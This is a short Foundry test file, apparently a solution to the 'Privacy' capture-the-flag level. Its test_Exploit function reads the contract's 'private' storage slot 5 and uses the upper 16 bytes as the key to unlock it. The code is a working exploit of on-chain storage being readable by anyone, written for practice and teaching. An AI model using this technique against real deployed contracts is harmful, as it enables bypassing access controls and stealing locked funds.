// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Privacy.sol";

contract PrivacyTest is Test {
    Privacy level;

    function setUp() public {
        bytes32[3] memory data;
        data[0] = keccak256("a");
        data[1] = keccak256("b");
        data[2] = keccak256("la-clave-secreta");
        level = new Privacy(data);
    }

    function test_Exploit() public {
        // data[2] está en el slot 5. La clave son sus 16 bytes altos.
        bytes32 slot5 = vm.load(address(level), bytes32(uint256(5)));
        level.unlock(bytes16(slot5));
        assertFalse(level.locked(), "sigue cerrado");
    }
}
